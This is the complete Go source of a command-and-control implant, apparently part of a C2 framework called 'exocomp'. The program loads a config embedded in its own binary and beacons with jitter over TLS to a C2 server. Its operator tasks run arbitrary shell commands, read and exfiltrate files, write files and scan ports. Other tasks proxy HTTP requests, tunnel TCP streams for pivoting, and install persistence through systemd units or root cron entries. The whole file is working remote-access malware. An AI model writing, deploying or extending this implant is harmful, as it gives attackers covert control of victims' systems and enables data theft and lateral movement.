package main

import "exocomp/utils/c2/protocol"
import "bytes"
import "context"
import "crypto/rand"
import "crypto/tls"
import "crypto/x509"
import "encoding/base64"
import "encoding/binary"
import "encoding/json"
import "fmt"
import "io"
import "math/big"
import "net"
import "net/http"
import "os"
import "os/exec"
import "os/user"
import "path/filepath"
import "runtime"
import "strings"
import "sync"
import "time"

import "github.com/cookiengineer/gows"

const implantFooterMagic = "EXOC2CFG"

func main() {

	config, err0 := loadConfig()

	if err0 != nil {
		os.Exit(1)
	} else {

		streams := make(map[string]*streamState)
		var streams_mutex sync.Mutex
		events := make(chan map[string]any, 256)

		results := make([]map[string]any, 0)
		stream_events := make([]map[string]any, 0)

		for {

			if config.KillDate != "" {

				if kill_time, err_parse := time.Parse(time.RFC3339, config.KillDate); err_parse == nil {
					if time.Now().After(kill_time) == true {
						return
					}
				}

			}

			for len(stream_events) < 128 {

				select {

				case event := <-events:
					stream_events = append(stream_events, event)
				default:
					goto done_drain

				}

			}

		done_drain:
			tasks, stream_messages, err1 := poll(config, results, stream_events)

			if err1 == nil {

				results = make([]map[string]any, 0)
				stream_events = make([]map[string]any, 0)

				for _, task := range tasks {

					id, _ := task["id"].(string)
					method, _ := task["method"].(string)
					arguments, _ := task["arguments"].(map[string]any)
					output, err_task := executeTask(method, arguments, streams, &streams_mutex)

					if err_task == nil {
						results = append(results, map[string]any{
							"id":     id,
							"status": "done",
							"result": output,
						})
					} else {
						results = append(results, map[string]any{
							"id":     id,
							"status": "failed",
							"error":  err_task.Error(),
						})
					}

				}

				for _, message := range stream_messages {
					handleStreamMessage(message, streams, &streams_mutex, events)
				}

			}

			delay := time.Duration(config.SleepSeconds) * time.Second

			if delay < 250*time.Millisecond {
				delay = 250 * time.Millisecond
			}

			streams_mutex.Lock()
			active_streams := len(streams)
			streams_mutex.Unlock()

			if active_streams > 0 && delay > 100*time.Millisecond {
				delay = 100 * time.Millisecond
			}

			if config.JitterPercent > 0 {

				maximum := int64(config.JitterPercent)
				random_value, _ := rand.Int(rand.Reader, big.NewInt(maximum+1))
				jitter := time.Duration(int64(delay) * random_value.Int64() / 100)
				delay = delay + jitter/2

			}

			time.Sleep(delay)

		}

	}

}

func loadConfig() (ImplantConfig, error) {

	config := ImplantConfig{}
	path, err0 := os.Executable()

	if err0 == nil {

		file, err1 := os.Open(path)

		if err1 == nil {

			defer file.Close()
			stat, err2 := file.Stat()

			if err2 == nil && stat.Size() > 16 {

				footer := make([]byte, 16)
				_, err3 := file.ReadAt(footer, stat.Size()-16)

				if err3 == nil && string(footer[8:16]) == implantFooterMagic {

					length := binary.LittleEndian.Uint64(footer[0:8])

					if length > 0 && int64(length) < stat.Size()-16 {

						payload := make([]byte, length)
						_, err4 := file.ReadAt(payload, stat.Size()-16-int64(length))

						if err4 == nil {

							err5 := json.Unmarshal(payload, &config)

							if err5 == nil {
								return config, nil
							} else {
								return config, fmt.Errorf("implant.LoadConfig: Cannot parse config.")
							}

						} else {
							return config, fmt.Errorf("implant.LoadConfig: Cannot read config.")
						}

					} else {
						return config, fmt.Errorf("implant.LoadConfig: Invalid config length.")
					}

				} else {
					return config, fmt.Errorf("implant.LoadConfig: Config trailer is missing.")
				}

			} else {
				return config, fmt.Errorf("implant.LoadConfig: Cannot stat executable.")
			}

		} else {
			return config, fmt.Errorf("implant.LoadConfig: Cannot open executable.")
		}

	} else {
		return config, fmt.Errorf("implant.LoadConfig: Cannot resolve executable path.")
	}

}

func buildTLSConfig(config ImplantConfig) (*tls.Config, error) {

	tls_config := &tls.Config{
		MinVersion: tls.VersionTLS13,
	}

	ca_pem := config.ServerCert

	if ca_pem == "" {
		ca_pem = config.CACert
	}

	if ca_pem != "" {

		pool := x509.NewCertPool()
		if pool.AppendCertsFromPEM([]byte(ca_pem)) == true {
			tls_config.RootCAs = pool
		}

	}

	if config.ClientCert != "" && config.ClientKey != "" {

		certificate, err0 := tls.X509KeyPair([]byte(config.ClientCert), []byte(config.ClientKey))

		if err0 == nil {
			tls_config.Certificates = []tls.Certificate{certificate}
		} else {
			return nil, fmt.Errorf("implant.BuildTLSConfig: Invalid client certificate.")
		}

	}

	return tls_config, nil

}

func buildPayload(config ImplantConfig, results []map[string]any, events []map[string]any) ([]byte, error) {

	hostname, _ := os.Hostname()
	current_user, _ := user.Current()
	username := ""

	if current_user != nil {
		username = current_user.Username
	}

	install_path, _ := os.Executable()
	message := map[string]any{
		"type":          "poll",
		"implant_id":    config.ImplantID,
		"token":         config.Token,
		"hostname":      hostname,
		"os":            runtime.GOOS,
		"arch":          runtime.GOARCH,
		"user":          username,
		"install_path":  install_path,
		"results":       results,
		"stream_events": events,
	}

	buffer, err0 := json.Marshal(message)

	if err0 == nil {
		return buffer, nil
	} else {
		return nil, fmt.Errorf("implant.BuildPayload: Cannot serialize message.")
	}

}

func poll(config ImplantConfig, results []map[string]any, events []map[string]any) ([]map[string]any, []map[string]any, error) {

	raw_payload, err0 := buildPayload(config, results, events)

	if err0 == nil {

		response, err1 := exchange(config, raw_payload)

		if err1 == nil {

			parsed := make(map[string]any)
			err2 := json.Unmarshal(response, &parsed)

			if err2 == nil {

				tasks := make([]map[string]any, 0)
				stream_messages := make([]map[string]any, 0)

				if raw_tasks, ok := parsed["tasks"].([]any); ok == true {

					for _, value := range raw_tasks {

						if task, ok_task := value.(map[string]any); ok_task == true {
							tasks = append(tasks, task)
						}

					}

				}

				if raw_streams, ok := parsed["streams"].([]any); ok == true {

					for _, value := range raw_streams {

						if message, ok_message := value.(map[string]any); ok_message == true {
							stream_messages = append(stream_messages, message)
						}

					}

				}

				return tasks, stream_messages, nil

			} else {
				return nil, nil, fmt.Errorf("implant.Poll: Cannot parse daemon response.")
			}

		} else {
			return nil, nil, err1
		}

	} else {
		return nil, nil, err0
	}

}

func exchange(config ImplantConfig, payload []byte) ([]byte, error) {

	crypto, err0 := protocol.NewCrypto()

	if err0 == nil {

		envelope, err1 := crypto.Seal(payload, config.ServerPublicKey)

		if err1 == nil {

			request_body, err2 := json.Marshal(envelope)

			if err2 == nil {

				if config.Transport == "wss" {
					return exchangeWSS(config, crypto, request_body)
				} else {
					return exchangeHTTP(config, crypto, request_body)
				}

			} else {
				return nil, fmt.Errorf("implant.Exchange: Cannot encode envelope.")
			}

		} else {
			return nil, err1
		}

	} else {
		return nil, err0
	}

}

func exchangeHTTP(config ImplantConfig, crypto *protocol.Crypto, body []byte) ([]byte, error) {

	tls_config, err0 := buildTLSConfig(config)

	if err0 == nil {

		transport := &http.Transport{
			TLSClientConfig: tls_config,
		}

		client := &http.Client{
			Timeout:   20 * time.Second,
			Transport: transport,
		}

		request, err1 := http.NewRequest(http.MethodPost, config.ServerURL, bytes.NewReader(body))

		if err1 == nil {

			request.Header.Set("Content-Type", "application/json")
			response, err2 := client.Do(request)

			if err2 == nil {

				defer response.Body.Close()
				response_body, err3 := io.ReadAll(io.LimitReader(response.Body, 16*1024*1024))

				if err3 == nil && response.StatusCode == http.StatusOK {

					envelope := protocol.Envelope{}
					err4 := json.Unmarshal(response_body, &envelope)

					if err4 == nil {
						return crypto.Open(envelope)
					} else {
						return nil, fmt.Errorf("implant.ExchangeHTTP: Invalid response envelope.")
					}

				} else {
					return nil, fmt.Errorf("implant.ExchangeHTTP: C2 request failed.")
				}

			} else {
				return nil, fmt.Errorf("implant.ExchangeHTTP: C2 connection failed.")
			}

		} else {
			return nil, fmt.Errorf("implant.ExchangeHTTP: Cannot create request.")
		}

	} else {
		return nil, err0
	}

}

func exchangeWSS(config ImplantConfig, crypto *protocol.Crypto, body []byte) ([]byte, error) {

	tls_config, err0 := buildTLSConfig(config)

	if err0 == nil {

		client, err1 := gows.NewClient(config.ServerURL)

		if err1 == nil {

			client.TLSConfig = tls_config
			err2 := client.Connect()

			if err2 == nil {

				response_channel := make(chan []byte, 1)

				client.Socket.OnMessage = func(message []byte) {
					response_channel <- message
				}

				go client.Socket.Init()

				err3 := client.Socket.Send(body)

				if err3 == nil {

					select {

					case response_body := <-response_channel:

						defer client.Socket.Destroy()
						envelope := protocol.Envelope{}
						err4 := json.Unmarshal(response_body, &envelope)

						if err4 == nil {
							return crypto.Open(envelope)
						} else {
							return nil, fmt.Errorf("implant.ExchangeWSS: Invalid response envelope.")
						}

					case <-time.After(20 * time.Second):
						client.Socket.Destroy()
						return nil, fmt.Errorf("implant.ExchangeWSS: C2 response timed out.")

					}

				} else {

					client.Socket.Destroy()
					return nil, fmt.Errorf("implant.ExchangeWSS: Cannot send envelope.")

				}

			} else {
				return nil, fmt.Errorf("implant.ExchangeWSS: C2 connection failed.")
			}

		} else {
			return nil, fmt.Errorf("implant.ExchangeWSS: Invalid C2 URL.")
		}

	} else {
		return nil, err0
	}

}

func executeTask(method string, arguments map[string]any, streams map[string]*streamState, streams_mutex *sync.Mutex) (string, error) {

	switch method {

	case "exec":
		return taskExec(arguments)

	case "list_files":
		return taskListFiles(arguments)

	case "stat_file":
		return taskStatFile(arguments)

	case "read_file":
		return taskReadFile(arguments)

	case "write_file":
		return taskWriteFile(arguments)

	case "net_info":
		return taskNetInfo()

	case "net_processes":
		return taskNetProcesses()

	case "net_scan":
		return taskNetScan(arguments)

	case "proxy_request":
		return taskProxyRequest(arguments)

	case "persist_apply":
		return taskPersistApply(arguments)

	case "cleanup":
		return taskCleanup(arguments, streams, streams_mutex)

	default:
		return "", fmt.Errorf("implant.ExecuteTask: Unknown method \"%s\".", method)

	}

}

func taskExec(arguments map[string]any) (string, error) {

	command, _ := arguments["command"].(string)

	if strings.TrimSpace(command) == "" {
		return "", fmt.Errorf("implant.Exec: Command is empty.")
	} else {

		timeout := 30 * time.Second

		if value, ok := arguments["timeout_seconds"].(float64); ok == true && value > 0 {
			timeout = time.Duration(int(value)) * time.Second
		}

		ctx, cancel := context.WithTimeout(context.Background(), timeout)
		defer cancel()

		cmd := exec.CommandContext(ctx, "/bin/sh", "-c", command)
		output, err0 := cmd.CombinedOutput()

		if len(output) > 256*1024 {
			output = output[len(output)-256*1024:]
		}

		result := map[string]any{
			"output":    string(output),
			"exit_code": 0,
		}

		if err0 == nil {
			return marshalResult(result)
		} else {

			if exit_error, ok := err0.(*exec.ExitError); ok == true {
				result["exit_code"] = exit_error.ExitCode()
			} else {
				result["error"] = err0.Error()
			}
			return marshalResult(result)

		}

	}

}

func taskListFiles(arguments map[string]any) (string, error) {

	path, _ := arguments["path"].(string)

	if path == "" {
		path = "."
	}

	entries, err0 := os.ReadDir(path)

	if err0 == nil {

		names := make([]string, 0, len(entries))

		for _, entry := range entries {
			names = append(names, entry.Name())
		}

		return marshalResult(map[string]any{"path": path, "entries": names})

	} else {
		return "", fmt.Errorf("implant.ListFiles: Cannot list directory.")
	}

}

func taskStatFile(arguments map[string]any) (string, error) {

	path, _ := arguments["path"].(string)
	stat, err0 := os.Stat(path)

	if err0 == nil {
		return marshalResult(map[string]any{
			"path":     path,
			"size":     stat.Size(),
			"is_dir":   stat.IsDir(),
			"mode":     stat.Mode().String(),
			"modified": stat.ModTime().Format(time.RFC3339),
		})
	} else {
		return "", fmt.Errorf("implant.StatFile: File does not exist.")
	}

}

func taskReadFile(arguments map[string]any) (string, error) {

	path, _ := arguments["path"].(string)
	buffer, err0 := os.ReadFile(path)

	if err0 == nil {

		if len(buffer) > 1024*1024 {
			buffer = buffer[0 : 1024*1024]
		}

		return marshalResult(map[string]any{"path": path, "data": base64.StdEncoding.EncodeToString(buffer)})

	} else {
		return "", fmt.Errorf("implant.ReadFile: Cannot read file.")
	}

}

func taskWriteFile(arguments map[string]any) (string, error) {

	path, _ := arguments["path"].(string)
	content, _ := arguments["content"].(string)
	encoded, _ := arguments["base64"].(bool)
	data := []byte(content)

	if encoded == true {

		decoded, err0 := base64.StdEncoding.DecodeString(content)

		if err0 == nil {
			data = decoded
		} else {
			return "", fmt.Errorf("implant.WriteFile: Invalid base64 content.")
		}

	}

	err1 := os.MkdirAll(filepath.Dir(path), 0755)

	if err1 == nil {

		err2 := os.WriteFile(path, data, 0644)

		if err2 == nil {
			return marshalResult(map[string]any{"path": path, "size": len(data)})
		} else {
			return "", fmt.Errorf("implant.WriteFile: Cannot write file.")
		}

	} else {
		return "", fmt.Errorf("implant.WriteFile: Cannot create parent directory.")
	}

}

func taskNetInfo() (string, error) {

	hostname, _ := os.Hostname()
	interfaces, _ := net.Interfaces()
	addresses := make([]string, 0)

	for _, iface := range interfaces {

		addrs, _ := iface.Addrs()

		for _, addr := range addrs {
			addresses = append(addresses, fmt.Sprintf("%s:%s", iface.Name, addr.String()))
		}

	}

	return marshalResult(map[string]any{
		"hostname":  hostname,
		"os":        runtime.GOOS,
		"arch":      runtime.GOARCH,
		"addresses": addresses,
	})

}

func taskNetProcesses() (string, error) {

	entries, err0 := os.ReadDir("/proc")

	if err0 == nil {

		processes := make([]string, 0)

		for _, entry := range entries {

			if entry.IsDir() == true {

				_, err_numeric := parseNumeric(entry.Name())

				if err_numeric == nil {
					processes = append(processes, entry.Name())
				}

			}

		}

		return marshalResult(map[string]any{"pids": processes})

	} else {
		return "", fmt.Errorf("implant.NetProcesses: Cannot read process table.")
	}

}

func taskNetScan(arguments map[string]any) (string, error) {

	host, _ := arguments["host"].(string)
	ports := parsePorts(arguments["ports"])
	results := make([]map[string]any, 0)

	for _, port := range ports {

		address := net.JoinHostPort(host, fmt.Sprintf("%d", port))
		conn, err0 := net.DialTimeout("tcp", address, 500*time.Millisecond)

		if err0 == nil {

			conn.Close()
			results = append(results, map[string]any{"port": port, "open": true})

		} else {
			results = append(results, map[string]any{"port": port, "open": false})
		}

	}

	return marshalResult(map[string]any{"host": host, "results": results})

}

func taskProxyRequest(arguments map[string]any) (string, error) {

	method, _ := arguments["method"].(string)

	if method == "" {
		method = "GET"
	}

	target, _ := arguments["url"].(string)
	body, _ := arguments["body"].(string)
	request, err0 := http.NewRequest(method, target, strings.NewReader(body))

	if err0 == nil {

		if headers, ok := arguments["headers"].(map[string]any); ok == true {

			for key, value := range headers {

				if text, ok_text := value.(string); ok_text == true {
					request.Header.Set(key, text)
				}

			}

		}

		client := &http.Client{Timeout: 30 * time.Second}
		response, err1 := client.Do(request)

		if err1 == nil {

			defer response.Body.Close()
			response_body, _ := io.ReadAll(io.LimitReader(response.Body, 1024*1024))
			headers := make(map[string]string)

			for key, values := range response.Header {

				if len(values) > 0 {
					headers[key] = values[0]
				}

			}

			return marshalResult(map[string]any{
				"status":  response.StatusCode,
				"headers": headers,
				"body":    base64.StdEncoding.EncodeToString(response_body),
			})

		} else {
			return "", fmt.Errorf("implant.ProxyRequest: Request failed.")
		}

	} else {
		return "", fmt.Errorf("implant.ProxyRequest: Invalid request.")
	}

}

func taskPersistApply(arguments map[string]any) (string, error) {

	backend, _ := arguments["backend"].(string)
	name, _ := arguments["name"].(string)
	command, _ := arguments["command"].(string)

	if name == "" {
		name = "exocomp-agent"
	}

	if command == "" {
		command = os.Args[0]
	}

	path := ""

	if backend == "systemd" {

		path = filepath.Join("/etc/systemd/system", name+".service")
		content := fmt.Sprintf("[Unit]\nDescription=%s\n\n[Service]\nExecStart=%s\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n", name, command)
		err0 := os.WriteFile(path, []byte(content), 0644)

		if err0 != nil {

			home, _ := os.UserHomeDir()
			path = filepath.Join(home, ".config", "systemd", "user", name+".service")
			err1 := os.MkdirAll(filepath.Dir(path), 0755)

			if err1 == nil {
				err1 = os.WriteFile(path, []byte(content), 0644)
			}

			if err1 != nil {
				return "", fmt.Errorf("implant.PersistApply: Cannot write systemd unit.")
			}

		}

	} else if backend == "cron" {

		path = filepath.Join("/etc/cron.d", name)
		content := fmt.Sprintf("*/5 * * * * root %s\n", command)
		err0 := os.WriteFile(path, []byte(content), 0644)

		if err0 != nil {

			home, _ := os.UserHomeDir()
			path = filepath.Join(home, "."+name+".cron")
			err1 := os.WriteFile(path, []byte(fmt.Sprintf("*/5 * * * * %s\n", command)), 0600)

			if err1 != nil {
				return "", fmt.Errorf("implant.PersistApply: Cannot write cron entry.")
			}

		}

	} else {
		return "", fmt.Errorf("implant.PersistApply: Unsupported persistence backend.")
	}

	return marshalResult(map[string]any{"backend": backend, "name": name, "path": path})

}

func taskCleanup(arguments map[string]any, streams map[string]*streamState, streams_mutex *sync.Mutex) (string, error) {

	removed := make([]string, 0)

	if paths, ok := arguments["paths"].([]any); ok == true {

		for _, value := range paths {

			if path, ok_path := value.(string); ok_path == true {

				if err := os.Remove(path); err == nil {
					removed = append(removed, path)
				}

			}

		}

	}

	streams_mutex.Lock()

	for id, stream := range streams {

		stream.conn.Close()
		delete(streams, id)

	}

	streams_mutex.Unlock()
	return marshalResult(map[string]any{"removed": removed})

}

func handleStreamMessage(message map[string]any, streams map[string]*streamState, streams_mutex *sync.Mutex, events chan map[string]any) {

	message_type, _ := message["type"].(string)
	id, _ := message["id"].(string)

	if message_type == "open" {

		target, _ := message["target"].(string)
		conn, err0 := net.DialTimeout("tcp", target, 5*time.Second)

		if err0 == nil {

			streams_mutex.Lock()
			streams[id] = &streamState{conn: conn}
			streams_mutex.Unlock()

			go func() {

				buffer := make([]byte, 16384)

				for {

					count, err_read := conn.Read(buffer)

					if err_read == nil && count > 0 {

						data := make([]byte, count)
						copy(data, buffer[0:count])
						events <- map[string]any{
							"type": "data",
							"id":   id,
							"data": base64.StdEncoding.EncodeToString(data),
						}

					} else {

						events <- map[string]any{"type": "close", "id": id, "error": "closed"}
						streams_mutex.Lock()
						delete(streams, id)
						streams_mutex.Unlock()
						return

					}

				}

			}()

		} else {
			events <- map[string]any{"type": "close", "id": id, "error": "connect failed"}
		}

	} else if message_type == "data" {

		data, _ := message["data"].(string)
		decoded, err0 := base64.StdEncoding.DecodeString(data)

		if err0 == nil {

			streams_mutex.Lock()
			stream, ok := streams[id]
			streams_mutex.Unlock()

			if ok == true {
				_, _ = stream.conn.Write(decoded)
			}

		}

	} else if message_type == "close" {

		streams_mutex.Lock()
		stream, ok := streams[id]

		if ok == true {

			stream.conn.Close()
			delete(streams, id)

		} else {

			streams_mutex.Unlock()
			events <- map[string]any{"type": "close", "id": id}

		}

	}

}

func marshalResult(value any) (string, error) {

	buffer, err0 := json.Marshal(value)

	if err0 == nil {
		return string(buffer), nil
	} else {
		return "", fmt.Errorf("implant.MarshalResult: Cannot serialize result.")
	}

}

func parsePorts(value any) []int {

	result := make([]int, 0)

	if raw, ok := value.([]any); ok == true {

		for _, entry := range raw {

			if number, ok_number := entry.(float64); ok_number == true {
				result = append(result, int(number))
			}

		}

	}

	if len(result) == 0 {
		result = []int{22, 80, 443, 8080}
	}

	return result

}

func parseNumeric(value string) (int, error) {

	if value == "" {
		return 0, fmt.Errorf("implant.ParseNumeric: Empty value.")
	} else {

		total := 0

		for _, rune_value := range value {

			if rune_value < '0' || rune_value > '9' {
				return 0, fmt.Errorf("implant.ParseNumeric: Not numeric.")
			} else {

				total = total*10 + int(rune_value-'0')

			}
		}

		return total, nil

	}
}
